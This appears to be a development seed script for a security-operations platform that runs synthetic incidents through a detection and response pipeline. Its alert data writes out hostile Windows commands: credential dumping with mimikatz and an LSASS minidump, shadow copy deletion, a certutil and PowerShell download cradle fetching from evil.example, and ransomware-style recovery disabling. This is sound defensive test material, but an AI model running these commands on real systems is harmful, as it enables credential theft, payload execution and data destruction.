"""Dev-only: run a few synthetic incidents end to end so the Workbench has data.
Run inside the api container:  python scripts/seed_demo.py"""

import os
from pathlib import Path
from typing import Any
from uuid import UUID

from sqlalchemy import create_engine

from secops_api.agents.corpus_seed import load
from secops_api.agents.heuristic_backend import HeuristicBackend
from secops_api.agents.runtime import AgentRuntime
from secops_api.connectors.fakes import FakeEdr
from secops_api.control.orchestrator import Orchestrator
from secops_api.control.policy import OpaHttp
from secops_api.db import tenant_session
from secops_api.evidence.vault import EvidenceVault, FakeObjectStore
from secops_api.forensics.collector import FakeVelociraptor
from secops_api.graph.store import InMemoryGraph, import_cmdb
from secops_api.llm.gateway import LLMGateway
from secops_api.response import actions as act
from secops_api.response import reactive as r

TID = UUID("11111111-1111-1111-1111-111111111111")
eng = create_engine(os.environ["SECOPS_DATABASE_URL"])
g = InMemoryGraph()
cmdb = Path(os.environ["SECOPS_CMDB_CSV"]).read_text()
import_cmdb(g, str(TID), cmdb)
with tenant_session(TID, eng) as s:
    load(s, TID)
HeuristicBackend.PRICE = dict.fromkeys(HeuristicBackend.PRICE, 0.0)  # no model ran, so no cost
edr = FakeEdr({ln.split(",")[0]: {} for ln in cmdb.splitlines()[1:] if ln})
svc = r.Services(
    eng,
    LLMGateway(HeuristicBackend()),
    Orchestrator(OpaHttp(os.environ["SECOPS_OPA_URL"]), g),
    g,
    FakeVelociraptor(),
    EvidenceVault(FakeObjectStore()),
    act.Executor(edr, act.FakeEnvironment()),
    AgentRuntime(),
)


def alert(
    i: str, host: str, cmd: str, title: str, sev: int = 3, user: str = "jdoe"
) -> dict[str, Any]:
    return {
        "id": i,
        "title": title,
        "host": host,
        "user": user,
        "severity": sev,
        "signal_quality": 0.9,
        "tool": "edr",
        "events": [{"id": f"{i}-{n}", "text": c} for n, c in enumerate(cmd.split(" && "), 1)],
    }


iocs = {"hashes": ["9f86d081884c7d65"], "domains": ["evil.example"], "users": ["jdoe"]}
r.run_incident(
    svc,
    TID,
    alert("a1", "web-1", "mimikatz.exe sekurlsa::logonpasswords", "Credential dumping on web-1", 4),
    iocs,
)
# tier-1 host: a patch needs approval, so this one waits in the approval inbox
r.run_incident(
    svc,
    TID,
    alert("a2", "app-1", "vssadmin delete shadows /all /quiet", "Shadow copy deletion on app-1", 4),
    iocs,
)
# tier-0 host: nothing automatic is allowed
r.run_incident(
    svc, TID, alert("a3", "dc-1", "powershell -enc SQBFAFgA", "Encoded PowerShell on dc-1", 3), iocs
)
r.run_incident(
    svc,
    TID,
    alert("a4", "web-1", "C:\\Veeam\\backup-agent.exe --job nightly", "Backup agent activity", 1),
    {},
)
# More synthetic incidents so the dashboard shows a realistic mix. Verdicts and actions come from
# the pipeline, not from this file.
for a in [
    alert(
        "a5",
        "fin-ws-12",
        "certutil -urlcache -split -f http://evil.example/p.exe p.exe && "
        "powershell IEX (New-Object Net.WebClient).DownloadString('http://evil.example/s')",
        "Payload download via certutil on fin-ws-12",
        3,
        "mlee",
    ),
    alert(
        "a6",
        "hr-ws-04",
        "net user svc_sync Winter2026 /add",
        "Unexpected local account created on hr-ws-04",
        2,
        "rpatel",
    ),
    alert(
        "a7",
        "mail-1",
        "rundll32.exe C:\\Windows\\System32\\comsvcs.dll MiniDump 624 C:\\temp\\l.dmp full",
        "LSASS memory dump on mail-1",
        4,
        "svc_exchange",
    ),
    alert(
        "a8",
        "vpn-gw",
        "nltest /dclist:corp && whoami /all",
        "Domain discovery from vpn-gw",
        2,
        "contractor7",
    ),
    alert(
        "a9",
        "hr-ws-04",
        "bcdedit /set {default} recoveryenabled no && rename Q4-payroll.xlsx Q4-payroll.xlsx.locked",
        "Ransomware precursor on hr-ws-04",
        4,
        "rpatel",
    ),
    alert(
        "a10",
        "web-1",
        "wuauclt.exe windows update patch-window KB5034441",
        "Scheduled patching on web-1",
        1,
        "SYSTEM",
    ),
    alert("a11", "app-1", "ccmexec.exe sccm client inventory cycle", "SCCM inventory scan", 1),
]:
    r.run_incident(svc, TID, a, iocs if a["severity"] > 1 else {})
print("seeded")
